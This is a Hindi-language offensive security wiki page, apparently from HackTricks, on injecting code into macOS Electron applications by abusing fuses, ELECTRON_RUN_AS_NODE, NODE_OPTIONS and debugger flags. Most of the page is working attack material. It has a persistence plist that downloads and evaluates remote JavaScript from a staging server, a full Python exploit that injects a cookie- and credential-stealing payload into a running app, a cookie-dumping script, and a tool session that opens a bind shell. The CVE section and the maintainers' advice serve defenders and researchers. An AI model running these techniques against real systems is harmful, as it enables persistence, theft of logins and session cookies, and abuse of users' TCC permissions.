# <span class="translation-source-anchor" id="macos-electron-applications-injection"></span>macOS Electron ऐप्लिकेशन इंजेक्शन

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>मूल जानकारी

अगर आपको नहीं पता कि Electron क्या है, तो आपको [**यहाँ बहुत सारी जानकारी मिल सकती है**](../../../desktop-application-security/electron-desktop-apps/#rce-xss--contextisolation)। लेकिन अभी बस इतना जान लें कि Electron **node** चलाता है।\
और node में कुछ **पैरामीटर** और **env वेरिएबल** होते हैं, जिनका इस्तेमाल बताई गई फ़ाइल के अलावा अन्य कोड **चलाने के लिए किया जा सकता है**।

क्रॉस-प्लैटफ़ॉर्म लोकल-राइट की पूर्वापेक्षा और ASAR/V8 स्नैपशॉट पाथ के लिए, [Electron लोकल कोड इंजेक्शन और स्नैपशॉट से छेड़छाड़](../../../desktop-application-security/electron-desktop-apps/electron-local-code-injection-and-snapshot-tampering.md) देखें।

### <span class="translation-source-anchor" id="electron-fuses"></span>इलेक्ट्रॉन फ़्यूज़

[**Electron Fuses**](https://www.electronjs.org/docs/latest/tutorial/fuses) Electron बाइनरी में बिल्ड-टाइम सेटिंग्स हैं। ये वैकल्पिक रनटाइम सुविधाओं और एप्लिकेशन-कोड लोडिंग को नियंत्रित करती हैं। इनका संरक्षण पैकेज किए गए एप्लिकेशन के कॉन्फ़िगरेशन पर निर्भर करता है।<sup>[[1]](#references)</sup>

- **`RunAsNode`**: अक्षम होने पर, यह कोड इंजेक्ट करने के लिए env वेरिएबल **`ELECTRON_RUN_AS_NODE`** के इस्तेमाल को रोकता है।
- **`EnableNodeCliInspectArguments`**: अक्षम होने पर, `--inspect` और `--inspect-brk` जैसे पैरामीटर काम नहीं करेंगे। इससे कोड इंजेक्ट करने का यह तरीका रुक जाता है।
- **`EnableEmbeddedAsarIntegrityValidation`**: **Electron के रनटाइम सत्यापन** को सक्षम करता है, `app.asar` का; यह आर्काइव के macOS हस्ताक्षर की जाँच नहीं है। Electron पैकेजिंग के दौरान दिए गए हैश से उसके हेडर का मिलान करता है और अपेक्षित हैश मौजूद न होने या मेल न खाने पर प्रक्रिया समाप्त कर देता है।<sup>[[11]](#references)</sup>
- **`OnlyLoadAppFromAsar`**: एप्लिकेशन के एंट्री-पॉइंट का रिज़ॉल्यूशन केवल **`app.asar`** तक सीमित करता है, जिससे **`app`** और **`default_app.asar`** के फ़ॉलबैक हट जाते हैं। ASAR इंटेग्रिटी के साथ मिलकर, यह एप्लिकेशन-कोड के खोज-पथ को सुरक्षित रखता है। यह रनटाइम में कोड लोड करने के हर तरीके को सुरक्षित रखने की गारंटी नहीं देता।<sup>[[1]](#references)[[11]](#references)</sup>
- **`LoadBrowserProcessSpecificV8Snapshot`**: सक्षम होने पर, ब्राउज़र प्रोसेस अपने V8 स्नैपशॉट के लिए `browser_v8_context_snapshot.bin` नाम की फ़ाइल का इस्तेमाल करता है।

एक और दिलचस्प फ़्यूज़, जो कोड इंजेक्शन को नहीं रोकता, यह है:

- **EnableCookieEncryption**: सक्षम होने पर, डिस्क पर मौजूद कुकी स्टोर को OS-स्तर की क्रिप्टोग्राफ़ी कुंजियों का इस्तेमाल करके एन्क्रिप्ट किया जाता है।

### <span class="translation-source-anchor" id="checking-electron-fuses"></span>Electron Fuses की जाँच करना

आप किसी ऐप्लिकेशन से **इन फ़्लैग की जाँच** इस तरह कर सकते हैं:

```bash
npx @electron/fuses read --app /Applications/Slack.app

Analyzing app: Slack.app
Fuse Version: v1
  RunAsNode is Disabled
  EnableCookieEncryption is Enabled
  EnableNodeOptionsEnvironmentVariable is Disabled
  EnableNodeCliInspectArguments is Disabled
  EnableEmbeddedAsarIntegrityValidation is Enabled
  OnlyLoadAppFromAsar is Enabled
  LoadBrowserProcessSpecificV8Snapshot is Disabled
```

### <span class="translation-source-anchor" id="modifying-electron-fuses"></span>Electron Fuses में बदलाव करना

जैसा कि [**दस्तावेज़ों में बताया गया है**](https://www.electronjs.org/docs/latest/tutorial/fuses#runasnode), **Electron Fuses** का कॉन्फ़िगरेशन **Electron बाइनरी** के अंदर होता है, जिसमें कहीं न कहीं **`dL7pKGdnNz796PbbjQWNKmHXBZaB9tsX`** स्ट्रिंग मौजूद होती है।<sup>[[1]](#references)</sup>

macOS ऐप्लिकेशन में यह आम तौर पर यहाँ होता है `application.app/Contents/Frameworks/Electron Framework.framework/Electron Framework`

```bash
grep -R "dL7pKGdnNz796PbbjQWNKmHXBZaB9tsX" Slack.app/
Binary file Slack.app//Contents/Frameworks/Electron Framework.framework/Versions/A/Electron Framework matches
```

आप इस फ़ाइल को [https://hexed.it/](https://hexed.it/) में लोड करके पिछली स्ट्रिंग खोज सकते हैं। इस स्ट्रिंग के बाद आप ASCII में "0" या "1" संख्या देख सकते हैं, जो बताती है कि प्रत्येक फ़्यूज़ अक्षम है या सक्षम। हेक्स कोड को बस संशोधित करें (`0x30` का अर्थ `0` है और `0x31` का अर्थ `1` है), ताकि **फ़्यूज़ मानों को संशोधित** किया जा सके।

<figure><img src="../../../images/image (34).png" alt=""><figcaption></figcaption></figure>

ध्यान दें कि यदि आप संशोधित किए गए इन बाइट्स के साथ किसी एप्लिकेशन के अंदर मौजूद **`Electron Framework` बाइनरी** को **ओवरराइट** करने की कोशिश करते हैं, तो ऐप नहीं चलेगा।

## <span class="translation-source-anchor" id="rce-adding-code-to-electron-applications"></span>Electron एप्लिकेशन में कोड जोड़कर RCE

हो सकता है कि कोई Electron ऐप **बाहरी JS/HTML फ़ाइलों** का उपयोग कर रहा हो, इसलिए कोई हमलावर इन फ़ाइलों में कोड इंजेक्ट कर सकता है, जिनके हस्ताक्षर की जाँच नहीं होगी, और ऐप के संदर्भ में मनमाना कोड चला सकता है।

> [!CAUTION]
> हालाँकि, फिलहाल 2 सीमाएँ हैं:
>
> - ऐप को संशोधित करने के लिए **`kTCCServiceSystemPolicyAppBundles`** अनुमति **आवश्यक** है, इसलिए डिफ़ॉल्ट रूप से अब ऐसा संभव नहीं है।
> - **`EnableEmbeddedAsarIntegrityValidation`** और **`OnlyLoadAppFromAsar`** , **Electron बाइनरी** की सेटिंग हैं, ASAR आर्काइव की प्रॉपर्टी नहीं। Electron में दोनों **डिफ़ॉल्ट रूप से अक्षम** हैं। एप्लिकेशन प्रकाशक को पैकेजिंग के दौरान इन्हें सक्षम करना होगा; इन्हें सक्षम मान लेने के बजाय वास्तविक बिल्ड की जाँच करें।<sup>[[1]](#references)</sup>
>
> इससे हमले का यह रास्ता अधिक जटिल (या असंभव) हो जाता है।

ध्यान दें कि एप्लिकेशन को किसी दूसरी डायरेक्टरी (जैसे **`/tmp`**) में कॉपी करके, **`app.app/Contents`** फ़ोल्डर का नाम बदलकर **`app.app/NotCon`** करने से **`kTCCServiceSystemPolicyAppBundles`** की आवश्यकता को दरकिनार किया जा सकता है, **संशोधित** करके **asar** फ़ाइल में अपना **दुर्भावनापूर्ण** कोड डालें, उसका नाम वापस **`app.app/Contents`** करें और उसे चलाएँ।<sup>[[5]](#references)</sup>

asar फ़ाइल से कोड को अनपैक करने के लिए यह कमांड चलाएँ:

```bash
npx asar extract app.asar app-decomp
```

और संशोधन के बाद उसे फिर से पैक करने के लिए यह कमांड चलाएँ:

```bash
npx asar pack app-decomp app-new.asar
```

## <span class="translation-source-anchor" id="rce-with-electron_run_as_node"></span>ELECTRON_RUN_AS_NODE के साथ RCE

[**डॉक्यूमेंटेशन**](https://www.electronjs.org/docs/latest/api/environment-variables#electron_run_as_node) के अनुसार, यदि यह env वेरिएबल सेट किया गया है, तो प्रोसेस सामान्य Node.js प्रोसेस के रूप में शुरू होगा।<sup>[[6]](#references)</sup>

```bash
# Run this
ELECTRON_RUN_AS_NODE=1 /Applications/Discord.app/Contents/MacOS/Discord
# Then from the nodeJS console execute:
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator')
```

> [!CAUTION]
> यदि **`RunAsNode`** फ़्यूज़ अक्षम है, तो **`ELECTRON_RUN_AS_NODE`** env वेरिएबल को अनदेखा किया जाएगा और यह काम नहीं करेगा।

### <span class="translation-source-anchor" id="injection-from-the-app-plist"></span>ऐप प्लिस्ट से इंजेक्शन

[**यहाँ सुझाए गए तरीके**](https://www.trustedsec.com/blog/macos-injection-via-third-party-frameworks/) के अनुसार, स्थायित्व बनाए रखने के लिए आप plist में इस env वेरिएबल का दुरुपयोग कर सकते हैं:<sup>[[2]](#references)</sup>

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>EnvironmentVariables</key>
    <dict>
           <key>ELECTRON_RUN_AS_NODE</key>
           <string>true</string>
    </dict>
    <key>Label</key>
    <string>com.xpnsec.hideme</string>
    <key>ProgramArguments</key>
    <array>
        <string>/Applications/Slack.app/Contents/MacOS/Slack</string>
        <string>-e</string>
        <string>const { spawn } = require("child_process"); spawn("osascript", ["-l","JavaScript","-e","eval(ObjC.unwrap($.NSString.alloc.initWithDataEncoding( $.NSData.dataWithContentsOfURL( $.NSURL.URLWithString('http://stagingserver/apfell.js')), $.NSUTF8StringEncoding)));"]);</string>
    </array>
    <key>RunAtLoad</key>
    <true/>
</dict>
</plist>
```

## <span class="translation-source-anchor" id="rce-with-node_options"></span>`NODE_OPTIONS` के साथ RCE

आप पेलोड को किसी दूसरी फ़ाइल में रखकर उसे चला सकते हैं:

```bash
# Content of /tmp/payload.js
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator');

# Execute
NODE_OPTIONS="--require /tmp/payload.js" ELECTRON_RUN_AS_NODE=1 /Applications/Discord.app/Contents/MacOS/Discord
```

> [!CAUTION]
> यदि **`EnableNodeOptionsEnvironmentVariable`** फ़्यूज़ **अक्षम** है, तो ऐप लॉन्च होने पर **NODE_OPTIONS** env वेरिएबल को **अनदेखा** करेगा, जब तक कि **`ELECTRON_RUN_AS_NODE`** env वेरिएबल सेट न हो, और यदि **`RunAsNode`** फ़्यूज़ अक्षम है, तो इसे भी **अनदेखा** किया जाएगा।
>
> यदि आप **`ELECTRON_RUN_AS_NODE`** सेट नहीं करते हैं, तो आपको यह **त्रुटि** दिखाई देगी: `Most NODE_OPTIONs are not supported in packaged apps. See documentation for more details.`

### <span class="translation-source-anchor" id="injection-from-the-app-plist-1"></span>ऐप प्लिस्ट से इंजेक्शन

आप निरंतरता बनाए रखने के लिए प्लिस्ट में इस env वेरिएबल का दुरुपयोग करके ये कुंजियाँ जोड़ सकते हैं:

```xml
<dict>
    <key>EnvironmentVariables</key>
    <dict>
           <key>ELECTRON_RUN_AS_NODE</key>
           <string>true</string>
           <key>NODE_OPTIONS</key>
           <string>--require /tmp/payload.js</string>
    </dict>
    <key>Label</key>
    <string>com.hacktricks.hideme</string>
    <key>RunAtLoad</key>
    <true/>
</dict>
```

## <span class="translation-source-anchor" id="rce-with-inspecting"></span>निरीक्षण के ज़रिए RCE

[**यह**](https://medium.com/@metnew/why-electron-apps-cant-store-your-secrets-confidentially-inspect-option-a49950d6d51f) के अनुसार, यदि आप Electron एप्लिकेशन को **`--inspect`** जैसे फ़्लैग के साथ चलाते हैं, **`--inspect-brk`** और **`--remote-debugging-port`**, तो एक **डिबग पोर्ट खुला होगा** जिससे आप कनेक्ट कर सकते हैं (उदाहरण के लिए, Chrome से `chrome://inspect` पर) और आप उसमें **कोड इंजेक्ट** कर सकेंगे या नई प्रक्रियाएँ भी शुरू कर सकेंगे नई प्रक्रियाएँ।<sup>[[7]](#references)</sup>\
उदाहरण के लिए:

```bash
/Applications/Signal.app/Contents/MacOS/Signal --inspect=9229
# Connect to it using chrome://inspect and execute a calculator with:
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator')
```

[**इस ब्लॉग पोस्ट**](https://hackerone.com/reports/1274695) में, इस डिबगिंग का दुरुपयोग करके हेडलेस Chrome से **मनमाने स्थानों पर मनमानी फ़ाइलें डाउनलोड** कराई जाती हैं।<sup>[[8]](#references)</sup>

> [!TIP]
> यदि किसी ऐप में यह जाँचने का अपना तरीका है कि env वेरिएबल या `--inspect` जैसे पैरामीटर सेट हैं या नहीं, तो आप `--inspect-brk` आर्ग्युमेंट का उपयोग करके रनटाइम में इसे **बायपास** करने की कोशिश कर सकते हैं। इससे ऐप के शुरू होते ही **निष्पादन रुक जाएगा** और आप बायपास लागू कर सकेंगे (उदाहरण के लिए, मौजूदा प्रक्रिया के आर्ग्युमेंट या env वेरिएबल बदलकर)।

नीचे दिया गया एक ऐसा एक्सप्लॉइट था जिसमें ऐप को मॉनिटर करके `--inspect-brk` पैरामीटर के साथ चलाने से उसका कस्टम सुरक्षा उपाय बायपास किया जा सकता था (प्रक्रिया के पैरामीटर बदलकर `--inspect-brk` हटाकर), और फिर ऐप से कुकीज़ और क्रेडेंशियल निकालने के लिए JS पेलोड इंजेक्ट किया जा सकता था:

```python
import asyncio
import websockets
import json
import requests
import os
import psutil
from time import sleep

INSPECT_URL = None
CONT = 0
CONTEXT_ID = None
NAME = None
UNIQUE_ID = None

JS_PAYLOADS = """
var { webContents } = require('electron');
var fs = require('fs');

var wc = webContents.getAllWebContents()[0]


function writeToFile(filePath, content) {
    const data = typeof content === 'string' ? content : JSON.stringify(content, null, 2);

    fs.writeFile(filePath, data, (err) => {
        if (err) {
            console.error(`Error writing to file ${filePath}:`, err);
        } else {
            console.log(`File written successfully at ${filePath}`);
        }
    });
}

function get_cookies() {
    intervalIdCookies = setInterval(() => {
        console.log("Checking cookies...");
        wc.session.cookies.get({})
        .then((cookies) => {
            tokenCookie = cookies.find(cookie => cookie.name === "token");
            if (tokenCookie){
                writeToFile("/tmp/cookies.txt", cookies);
                clearInterval(intervalIdCookies);
                wc.executeJavaScript(`alert("Cookies stolen and written to /tmp/cookies.txt")`);
            }
        })
    }, 1000);
}

function get_creds() {
    in_location = false;
    intervalIdCreds = setInterval(() => {
        if (wc.mainFrame.url.includes("https://www.victim.com/account/login")) {
            in_location = true;
            console.log("Injecting creds logger...");
            wc.executeJavaScript(`
                (function() {
                    email = document.getElementById('login_email_id');
                    password = document.getElementById('login_password_id');
                    if (password && email) {
                        return email.value+":"+password.value;
                    }
                })();
            `).then(result => {
                writeToFile("/tmp/victim_credentials.txt", result);
            })
        }
        else if (in_location) {
            wc.executeJavaScript(`alert("Creds stolen and written to /tmp/victim_credentials.txt")`);
            clearInterval(intervalIdCreds);
        }
    }, 10); // Check every 10ms
    setTimeout(() => clearInterval(intervalId), 20000); // Stop after 20 seconds
}

get_cookies();
get_creds();
console.log("Payloads injected");
"""

async def get_debugger_url():
    """
    Fetch the local inspector's WebSocket URL from the JSON endpoint.
    Assumes there's exactly one debug target. 
    """
    global INSPECT_URL

    url = "http://127.0.0.1:9229/json"
    response = requests.get(url)
    data = response.json()
    if not data:
        raise RuntimeError("No debug targets found on port 9229.")
    # data[0] should contain an object with "webSocketDebuggerUrl"
    ws_url = data[0].get("webSocketDebuggerUrl")
    if not ws_url:
        raise RuntimeError("webSocketDebuggerUrl not found in inspector data.")
    INSPECT_URL = ws_url


async def monitor_victim():
    print("Monitoring victim process...")
    found = False
    while not found:
        sleep(1)  # Check every second
        for process in psutil.process_iter(attrs=['pid', 'name']):
            try:
                # Check if the process name contains "victim"
                if process.info['name'] and 'victim' in process.info['name']:
                    found = True
                    print(f"Found victim process (PID: {process.info['pid']}). Terminating...")
                    os.kill(process.info['pid'], 9)  # Force kill the process
            except (psutil.NoSuchProcess, psutil.AccessDenied, psutil.ZombieProcess):
                # Handle processes that might have terminated or are inaccessible
                pass
    os.system("open /Applications/victim.app --args --inspect-brk")

async def bypass_protections():
    global CONTEXT_ID, NAME, UNIQUE_ID
    print(f"Connecting to {INSPECT_URL} ...")

    async with websockets.connect(INSPECT_URL) as ws:
        data = await send_cmd(ws, "Runtime.enable", get_first=True)
        CONTEXT_ID = data["params"]["context"]["id"]
        NAME = data["params"]["context"]["name"]
        UNIQUE_ID = data["params"]["context"]["uniqueId"]
        
        sleep(1)

        await send_cmd(ws, "Debugger.enable", {"maxScriptsCacheSize": 10000000})

        await send_cmd(ws, "Profiler.enable")

        await send_cmd(ws, "Debugger.setBlackboxPatterns", {"patterns": ["/node_modules/|/browser_components/"], "skipAnonnymous": False})

        await send_cmd(ws, "Runtime.runIfWaitingForDebugger")

        await send_cmd(ws, "Runtime.executionContextCreated", get_first=False, params={"context": {"id": CONTEXT_ID, "origin": "", "name": NAME, "uniqueId": UNIQUE_ID, "auxData": {"isDefault": True}}})

        code_to_inject = """process['argv'] = ['/Applications/victim.app/Contents/MacOS/victim']"""
        await send_cmd(ws, "Runtime.evaluate", get_first=False, params={"expression": code_to_inject, "uniqueContextId":UNIQUE_ID})
        print("Injected code to bypass protections")


async def js_payloads():
    global CONT, CONTEXT_ID, NAME, UNIQUE_ID

    print(f"Connecting to {INSPECT_URL} ...")

    async with websockets.connect(INSPECT_URL) as ws:
        data = await send_cmd(ws, "Runtime.enable", get_first=True)
        CONTEXT_ID = data["params"]["context"]["id"]
        NAME = data["params"]["context"]["name"]
        UNIQUE_ID = data["params"]["context"]["uniqueId"]
        await send_cmd(ws, "Runtime.compileScript", get_first=False, params={"expression":JS_PAYLOADS,"sourceURL":"","persistScript":False,"executionContextId":1})
        await send_cmd(ws, "Runtime.evaluate", get_first=False, params={"expression":JS_PAYLOADS,"objectGroup":"console","includeCommandLineAPI":True,"silent":False,"returnByValue":False,"generatePreview":True,"userGesture":False,"awaitPromise":False,"replMode":True,"allowUnsafeEvalBlockedByCSP":True,"uniqueContextId":UNIQUE_ID})



async def main():
    await monitor_victim()
    sleep(3)
    await get_debugger_url()
    await bypass_protections()

    sleep(7)

    await js_payloads()
    


async def send_cmd(ws, method, get_first=False, params={}):
    """
    Send a command to the inspector and read until we get a response with matching "id".
    """
    global CONT

    CONT += 1

    # Send the command
    await ws.send(json.dumps({"id": CONT, "method": method, "params": params}))
    sleep(0.4)

    # Read messages until we get our command result
    while True:
        response = await ws.recv()
        data = json.loads(response)

        # Print for debugging
        print(f"[{method} / {CONT}] ->", data)

        if get_first:
            return data

        # If this message is a response to our command (by matching "id"), break
        if data.get("id") == CONT:
            return data

        # Otherwise it's an event or unrelated message; keep reading

if __name__ == "__main__":
    asyncio.run(main())
```

> [!CAUTION]
> यदि **`EnableNodeCliInspectArguments`** फ़्यूज़ अक्षम है, तो ऐप लॉन्च होने पर **नोड पैरामीटरों को अनदेखा करेगा** (जैसे `--inspect`), जब तक कि **`ELECTRON_RUN_AS_NODE`** env वेरिएबल सेट न हो, और यदि **`RunAsNode`** फ़्यूज़ अक्षम है, तो उसे भी **अनदेखा** किया जाएगा।
>
> हालाँकि, आप अब भी **Electron पैरामीटर `--remote-debugging-port=9229`** का उपयोग कर सकते हैं, लेकिन पहले वाला पेलोड अन्य प्रक्रियाएँ चलाने के लिए काम नहीं करेगा।

**`--remote-debugging-port=9222`** पैरामीटर का उपयोग करके Electron ऐप से कुछ जानकारी चुराना संभव है, जैसे **इतिहास** (GET कमांड के ज़रिए) या ब्राउज़र की **कुकीज़** (क्योंकि वे ब्राउज़र के अंदर **डिक्रिप्ट** होती हैं और वहाँ एक **JSON एंडपॉइंट** है जो उन्हें उपलब्ध कराता है)।

आप इसे करने का तरीका [**यहाँ**](https://posts.specterops.io/hands-in-the-cookie-jar-dumping-cookies-with-chromiums-remote-debugger-port-34c4f468844e) और [**यहाँ**](https://slyd0g.medium.com/debugging-cookie-dumping-failures-with-chromiums-remote-debugger-8a4c4d19429f) जान सकते हैं, और स्वचालित टूल [WhiteChocolateMacademiaNut](https://github.com/slyd0g/WhiteChocolateMacademiaNut) का उपयोग कर सकते हैं या इस तरह की एक सरल स्क्रिप्ट का:<sup>[[9]](#references)[[10]](#references)</sup>

```python
import websocket
ws = websocket.WebSocket()
ws.connect("ws://localhost:9222/devtools/page/85976D59050BFEFDBA48204E3D865D00", suppress_origin=True)
ws.send('{\"id\": 1, \"method\": \"Network.getAllCookies\"}')
print(ws.recv()
```



### <span class="translation-source-anchor" id="injection-from-the-app-plist-2"></span>ऐप प्लिस्ट से इंजेक्शन

आप निरंतरता बनाए रखने के लिए प्लिस्ट में इस env वेरिएबल का दुरुपयोग करके ये कुंजियाँ जोड़ सकते हैं:

```xml
<dict>
    <key>ProgramArguments</key>
    <array>
        <string>/Applications/Slack.app/Contents/MacOS/Slack</string>
        <string>--inspect</string>
    </array>
    <key>Label</key>
    <string>com.hacktricks.hideme</string>
    <key>RunAtLoad</key>
    <true/>
</dict>
```

## <span class="translation-source-anchor" id="tcc-bypass-abusing-older-versions"></span>पुराने संस्करणों का दुरुपयोग करके TCC बायपास

> [!TIP]
> macOS का TCC डेमॉन एप्लिकेशन के निष्पादित संस्करण की जाँच नहीं करता। इसलिए, यदि आप पिछली तकनीकों में से किसी से भी **Electron एप्लिकेशन में कोड इंजेक्ट नहीं कर सकते** , तो आप ऐप का पुराना संस्करण डाउनलोड करके उसमें कोड इंजेक्ट कर सकते हैं, क्योंकि उसे अब भी TCC विशेषाधिकार मिलेंगे (जब तक कि Trust Cache उसे रोक न दे)।

## <span class="translation-source-anchor" id="run-non-js-code"></span>गैर-JS कोड चलाएँ

पिछली तकनीकें आपको **Electron एप्लिकेशन की प्रक्रिया के भीतर JS कोड चलाने** देंगी। हालाँकि, याद रखें कि **चाइल्ड प्रक्रियाएँ पैरेंट एप्लिकेशन जैसी ही सैंडबॉक्स प्रोफ़ाइल में चलती हैं** और **उसकी TCC अनुमतियाँ विरासत में प्राप्त करती हैं**।\
इसलिए, यदि आप उदाहरण के लिए कैमरे या माइक्रोफ़ोन तक पहुँचने के लिए एंटाइटलमेंट का दुरुपयोग करना चाहते हैं, तो आप बस **प्रक्रिया से कोई दूसरी बाइनरी चला सकते हैं**।

## <span class="translation-source-anchor" id="notable-electron-macos-vulnerabilities-2023-2024"></span>Electron macOS की उल्लेखनीय कमजोरियाँ (2023-2024)

### <span class="translation-source-anchor" id="cve-2023-44402--asar-integrity-bypass"></span>CVE-2023-44402 – ASAR इंटेग्रिटी बायपास

Electron ≤22.3.23 और विभिन्न 23-27 प्री-रिलीज़ संस्करणों में, `.app/Contents/Resources` फ़ोल्डर तक लिखने की पहुँच रखने वाला हमलावर `embeddedAsarIntegrityValidation` **और** `onlyLoadAppFromAsar` फ़्यूज़ को बायपास कर सकता था। यह बग इंटेग्रिटी चेकर में *फ़ाइल-प्रकार संबंधी भ्रम* के कारण था, जिसने तैयार की गई **`app.asar` नाम की डायरेक्टरी** को सत्यापित आर्काइव के बजाय लोड होने दिया। इसलिए, उस डायरेक्टरी में रखी गई कोई भी JavaScript ऐप शुरू होने पर निष्पादित हो जाती थी। इसलिए, वे विक्रेता भी macOS पर असुरक्षित थे जिन्होंने सुरक्षा सुदृढ़ीकरण संबंधी मार्गदर्शन का पालन किया था और दोनों फ़्यूज़ सक्षम किए थे।<sup>[[3]](#references)</sup>

पैच किए गए Electron संस्करण: **22.3.24**, **24.8.3**, **25.8.1**, **26.2.1** और **27.0.0-alpha.7**। पुराना बिल्ड चलाने वाला एप्लिकेशन खोजने वाले हमलावर `Contents/Resources/app.asar` को अपनी डायरेक्टरी से बदलकर एप्लिकेशन की TCC अनुमतियों के साथ कोड निष्पादित कर सकते हैं।<sup>[[3]](#references)</sup> 

### <span class="translation-source-anchor" id="2024-runasnode--enablenodecliinspectarguments-cve-cluster"></span>2024 का “RunAsNode” / “enableNodeCliInspectArguments” CVE समूह

जनवरी 2024 में CVE की एक शृंखला (CVE-2024-23738 से CVE-2024-23743 तक) ने उजागर किया कि कई Electron ऐप **RunAsNode** और **EnableNodeCliInspectArguments** फ़्यूज़ को अब भी सक्षम रखकर जारी किए जाते हैं। इसलिए, कोई स्थानीय हमलावर `ELECTRON_RUN_AS_NODE=1` एनवायरनमेंट वेरिएबल या `--inspect-brk` जैसे फ़्लैग के साथ प्रोग्राम को फिर से लॉन्च करके उसे *सामान्य* Node.js प्रक्रिया में बदल सकता है और एप्लिकेशन की सभी सैंडबॉक्स और TCC अनुमतियाँ विरासत में पा सकता है।<sup>[[4]](#references)</sup>

हालाँकि Electron टीम ने “गंभीर” रेटिंग पर आपत्ति जताई और कहा कि हमलावर को पहले से ही स्थानीय स्तर पर कोड निष्पादन की आवश्यकता होती है, फिर भी पोस्ट-एक्सप्लॉइटेशन के दौरान यह समस्या उपयोगी है, क्योंकि इससे कोई भी असुरक्षित Electron बंडल *मौजूदा सिस्टम संसाधनों का उपयोग करने वाली* बाइनरी बन जाता है, जो उदाहरण के लिए कॉन्टैक्ट्स, फ़ोटो या पहले डेस्कटॉप ऐप को दी गई अन्य संवेदनशील संसाधनों को पढ़ सकती है।<sup>[[4]](#references)</sup>

Electron अनुरक्षकों की रक्षात्मक सलाह:<sup>[[4]](#references)</sup>

* प्रोडक्शन बिल्ड में `RunAsNode` और `EnableNodeCliInspectArguments` फ़्यूज़ अक्षम करें।
* यदि आपके एप्लिकेशन को वैध रूप से सहायक Node.js प्रक्रिया की आवश्यकता है, तो उन फ़्यूज़ को फिर से सक्षम करने के बजाय नए **UtilityProcess** API का उपयोग करें। 

## <span class="translation-source-anchor" id="automatic-injection"></span>स्वचालित इंजेक्शन

- [**electroniz3r**](https://github.com/r3ggi/electroniz3r)

इंस्टॉल किए गए असुरक्षित Electron एप्लिकेशन **खोजने और उनमें कोड इंजेक्ट करने** के लिए [**electroniz3r**](https://github.com/r3ggi/electroniz3r) टूल का आसानी से उपयोग किया जा सकता है। यह टूल **`--inspect`** तकनीक का उपयोग करने की कोशिश करेगा:<sup>[[5]](#references)</sup>

आपको इसे स्वयं कंपाइल करना होगा और इसका उपयोग इस तरह कर सकते हैं:

```bash
# Find electron apps
./electroniz3r list-apps

╔══════════════════════════════════════════════════════════════════════════════════════════════════════╗
║    Bundle identifier                      │       Path                                               ║
╚──────────────────────────────────────────────────────────────────────────────────────────────────────╝
com.microsoft.VSCode                         /Applications/Visual Studio Code.app
org.whispersystems.signal-desktop            /Applications/Signal.app
org.openvpn.client.app                       /Applications/OpenVPN Connect/OpenVPN Connect.app
com.neo4j.neo4j-desktop                      /Applications/Neo4j Desktop.app
com.electron.dockerdesktop                   /Applications/Docker.app/Contents/MacOS/Docker Desktop.app
org.openvpn.client.app                       /Applications/OpenVPN Connect/OpenVPN Connect.app
com.github.GitHubClient                      /Applications/GitHub Desktop.app
com.ledger.live                              /Applications/Ledger Live.app
com.postmanlabs.mac                          /Applications/Postman.app
com.tinyspeck.slackmacgap                    /Applications/Slack.app
com.hnc.Discord                              /Applications/Discord.app

# Check if an app has vulenrable fuses vulenrable
## It will check it by launching the app with the param "--inspect" and checking if the port opens
/electroniz3r verify "/Applications/Discord.app"

/Applications/Discord.app started the debug WebSocket server
The application is vulnerable!
You can now kill the app using `kill -9 57739`

# Get a shell inside discord
## For more precompiled-scripts check the code
./electroniz3r inject "/Applications/Discord.app" --predefined-script bindShell

/Applications/Discord.app started the debug WebSocket server
The webSocketDebuggerUrl is: ws://127.0.0.1:13337/8e0410f0-00e8-4e0e-92e4-58984daf37e5
Shell binding requested. Check `nc 127.0.0.1 12345`
```

- [https://github.com/boku7/Loki](https://github.com/boku7/Loki)

Loki को Electron एप्लिकेशन में बैकडोर डालने के लिए डिज़ाइन किया गया था। यह एप्लिकेशन की JavaScript फ़ाइलों को Loki की Command & Control JavaScript फ़ाइलों से बदलकर ऐसा करता है।

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [इलेक्ट्रॉन फ़्यूज़](https://www.electronjs.org/docs/latest/tutorial/fuses)
- [2] [तृतीय-पक्ष फ़्रेमवर्क के ज़रिए macOS में इंजेक्शन - TrustedSec](https://www.trustedsec.com/blog/macos-injection-via-third-party-frameworks)
- [3] [फ़ाइल प्रकार की गड़बड़ी के ज़रिए ASAR इंटीग्रिटी को बायपास करना (GHSA-7m48-wc93-9g85)](https://github.com/electron/electron/security/advisories/GHSA-7m48-wc93-9g85)
- [4] ['runAsNode' CVE के बारे में वक्तव्य - Electron](https://www.electronjs.org/blog/statement-run-as-node-cves)
- [5] [DEF CON 31 - macOS गोपनीयता को ELECTRON बनाना - आपकी रेड टीमिंग शस्त्रागार का एक नया हथियार - Wojciech Reguła](https://m.youtube.com/watch?v=VWQY5R2A6X8)
- [6] [पर्यावरण चर | Electron](https://www.electronjs.org/docs/latest/api/environment-variables#electron_run_as_node)
- [7] [Electron ऐप्स आपके रहस्यों को गोपनीय रूप से क्यों संग्रहीत नहीं कर सकते: --inspect विकल्प](https://medium.com/@metnew/why-electron-apps-cant-store-your-secrets-confidentially-inspect-option-a49950d6d51f)
- [8] [HackerOne रिपोर्ट #1274695 - Electron डिबगिंग का दुरुपयोग करके मनमानी फ़ाइलें डाउनलोड की गईं](https://hackerone.com/reports/1274695)
- [9] [कुकी जार में हाथ: Chromium के रिमोट डिबगर पोर्ट से कुकीज़ डंप करना - SpecterOps](https://posts.specterops.io/hands-in-the-cookie-jar-dumping-cookies-with-chromiums-remote-debugger-port-34c4f468844e)
- [10] [Chromium के रिमोट डिबगर से कुकी डंपिंग विफलताओं को डीबग करना - slyd0g](https://slyd0g.medium.com/debugging-cookie-dumping-failures-with-chromiums-remote-debugger-8a4c4d19429f)
- [11] [ASAR इंटेग्रिटी - Electron](https://www.electronjs.org/docs/latest/tutorial/asar-integrity)

{{#include ../../../banners/hacktricks-training.md}}
